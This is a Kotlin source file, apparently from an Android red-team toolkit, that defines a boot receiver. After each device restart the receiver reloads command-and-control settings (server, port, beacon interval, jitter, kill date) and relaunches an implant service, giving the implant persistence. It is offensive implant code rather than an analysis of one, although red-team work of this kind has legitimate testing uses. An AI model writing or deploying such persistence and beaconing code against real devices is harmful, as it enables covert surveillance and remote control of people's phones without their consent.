package com.ollie.redteam

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import com.ollie.redteam.implant.ImplantModule
import com.ollie.redteam.implant.C2Config

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == Intent.ACTION_BOOT_COMPLETED || intent.action == "android.intent.action.QUICKBOOT_POWERON") {
            // Restore implant if configured
            val prefs = context.getSharedPreferences("implant_config", Context.MODE_PRIVATE)
            val serverUrl = prefs.getString("server_url", "") ?: return
            val serverPort = prefs.getInt("server_port", 0)
            if (serverPort == 0) return

            val config = C2Config(
                serverUrl = serverUrl,
                serverPort = serverPort,
                useTls = prefs.getBoolean("use_tls", true),
                callbackInterval = prefs.getLong("callback_interval", 30000),
                jitterPercent = prefs.getInt("jitter_percent", 20),
                killDate = prefs.getLong("kill_date", 0)
            )

            val implantModule = ImplantModule.getInstance(context)
            implantModule.initialize(config)
            val serviceIntent = Intent(context, ImplantModule.ImplantService::class.java)
            serviceIntent.putExtra("config", config)
            context.startForegroundService(serviceIntent)
        }
    }
}